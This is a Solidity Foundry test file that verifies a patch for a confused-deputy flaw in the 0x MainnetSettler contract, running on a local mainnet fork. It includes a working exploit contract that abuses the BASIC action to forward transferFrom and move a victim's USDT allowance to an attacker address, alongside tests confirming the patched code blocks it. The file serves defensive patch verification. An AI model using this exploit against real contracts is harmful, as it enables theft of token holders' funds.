// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the 0x MainnetSettler (March 2025) BASIC-action confused deputy.
//
// The fix (patch/fix.diff): basicSellToPool() reverts with ConfusedDeputy() when the
// calldata it is about to forward to `pool` starts with the transferFrom selector, so the
// Settler can never spend an allowance someone granted it. The patched runtime in
// patch/runtime/<address>.hex is the patched verified source compiled with the on-chain
// contract's exact settings (solc 0.8.25, viaIR, the original reproduces the deployed
// bytecode), immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-03-ZeroExSettler_exp --match-path test/ZeroExSettler_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external;
    function transferFrom(address, address, uint256) external;
}

interface IMainnetSettlerP {
    struct AllowedSlippage {
        address recipient;
        address buyToken;
        uint256 minAmountOut;
    }

    function execute(AllowedSlippage calldata slippage, bytes[] calldata actions, bytes32 zidAndAffiliate)
        external
        payable
        returns (bool);
}

address constant P_ATTACKER = 0xC58A769E3089792670DFf22aB85A11983816323b;
address constant P_SETTLER = 0x0d0E364aa7852291883C162B22D6D81f6355428F;
address constant P_USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant P_VICTIM = 0x4D387992614Ff184fb587D590b76C00c48057b4b;
uint256 constant P_STOLEN = 3_008_000_000;
bytes4 constant P_BASIC = 0x38c9c147; // BASIC(address,uint256,address,uint256,bytes)
bytes32 constant P_ZID = 0xa00dda5ed0267accdf4ac6940000000000000000000000000000000000000000;

/// The DeFiHackLabs attack from test/ZeroExSettler_exp.sol (SettlerExploit.attack()),
/// unchanged, so it can run against both versions.
contract SettlerExploitP {
    function attack() external {
        bytes memory transferCall =
            abi.encodeWithSelector(IERC20Min.transferFrom.selector, P_VICTIM, P_ATTACKER, P_STOLEN);

        bytes[] memory actions = new bytes[](1);
        actions[0] = abi.encodeWithSelector(P_BASIC, address(0), uint256(10_000), P_USDT, uint256(0), transferCall);

        IMainnetSettlerP.AllowedSlippage memory slippage =
            IMainnetSettlerP.AllowedSlippage({recipient: address(0), buyToken: address(0), minAmountOut: 0});

        IMainnetSettlerP(P_SETTLER).execute(slippage, actions, P_ZID);
    }
}

/// An honest BASIC call: the taker sends USDT to the Settler, then uses BASIC with
/// sellToken == pool == USDT to forward 100% of the Settler's balance to a recipient
/// (the token branch patches the amount into `transfer(recipient, amount)` at offset 36).
contract HonestBasicUser {
    function forward(address recipient, uint256 amount) external {
        IERC20Min(P_USDT).transfer(P_SETTLER, amount);
        bytes memory transferCall = abi.encodeWithSelector(IERC20Min.transfer.selector, recipient, uint256(0));
        bytes[] memory actions = new bytes[](1);
        actions[0] = abi.encodeWithSelector(P_BASIC, P_USDT, uint256(10_000), P_USDT, uint256(36), transferCall);
        IMainnetSettlerP.AllowedSlippage memory slippage =
            IMainnetSettlerP.AllowedSlippage({recipient: address(0), buyToken: address(0), minAmountOut: 0});
        IMainnetSettlerP(P_SETTLER).execute(slippage, actions, bytes32(0));
    }
}

contract ZeroExSettlerPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x0d0e364aa7852291883c162b22d6d81f6355428f.hex";
    IERC20Min constant usdt = IERC20Min(P_USDT);
    // The fork state already has code at this test contract's first CREATE address
    // (the original testExploit fails with CreateCollision), so deploy with CREATE2.
    bytes32 constant SALT = keccak256("ZeroExSettler_patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22_022_764);
        vm.label(P_SETTLER, "0x MainnetSettler");
        vm.label(P_USDT, "USDT");
        vm.label(P_VICTIM, "USDT allowance victim");
        vm.label(P_ATTACKER, "Attacker");
    }

    function _applyPatch() internal {
        vm.etch(P_SETTLER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack moves the victim's whole balance to the attacker.
    function test_vulnerable_allowanceDrained() public {
        uint256 victimBefore = usdt.balanceOf(P_VICTIM);
        uint256 attackerBefore = usdt.balanceOf(P_ATTACKER);
        new SettlerExploitP{salt: SALT}().attack();
        emit log_named_decimal_uint("vulnerable: victim lost USDT", victimBefore - usdt.balanceOf(P_VICTIM), 6);
        emit log_named_decimal_uint("vulnerable: attacker gained USDT", usdt.balanceOf(P_ATTACKER) - attackerBefore, 6);
        assertEq(victimBefore - usdt.balanceOf(P_VICTIM), P_STOLEN);
        assertEq(usdt.balanceOf(P_ATTACKER) - attackerBefore, P_STOLEN);
    }

    /// The patched Settler refuses to forward transferFrom: the victim keeps its USDT and allowance.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = usdt.balanceOf(P_VICTIM);
        uint256 attackerBefore = usdt.balanceOf(P_ATTACKER);
        uint256 allowanceBefore = usdt.allowance(P_VICTIM, P_SETTLER);
        SettlerExploitP exploit = new SettlerExploitP{salt: SALT}();

        vm.expectRevert(abi.encodeWithSignature("ConfusedDeputy()"));
        exploit.attack();

        emit log_named_decimal_uint("patched: victim USDT", usdt.balanceOf(P_VICTIM), 6);
        emit log_named_decimal_uint("patched: attacker USDT", usdt.balanceOf(P_ATTACKER), 6);
        assertEq(usdt.balanceOf(P_VICTIM), victimBefore, "victim keeps its USDT");
        assertEq(usdt.balanceOf(P_VICTIM), P_STOLEN);
        assertEq(usdt.balanceOf(P_ATTACKER), attackerBefore, "attacker gains nothing");
        assertEq(usdt.allowance(P_VICTIM, P_SETTLER), allowanceBefore, "allowance untouched");
    }

    /// The BASIC action still works for an honest call: the token branch patches the Settler's
    /// balance into transfer(recipient, amount) and forwards it.
    function test_patched_basicActionStillForwards() public {
        _applyPatch();
        HonestBasicUser user = new HonestBasicUser{salt: SALT}();
        address recipient = makeAddr("recipient");
        uint256 amount = 1_000_000_000; // 1,000 USDT
        deal(P_USDT, address(user), amount);
        uint256 settlerBefore = usdt.balanceOf(P_SETTLER); // any dust already held is forwarded too

        user.forward(recipient, amount);

        emit log_named_decimal_uint("patched: recipient USDT via BASIC", usdt.balanceOf(recipient), 6);
        assertEq(usdt.balanceOf(recipient), amount + settlerBefore, "recipient receives the Settler's whole balance");
        assertEq(usdt.balanceOf(P_SETTLER), 0, "nothing left in the Settler");
        assertEq(usdt.balanceOf(address(user)), 0);
    }
}
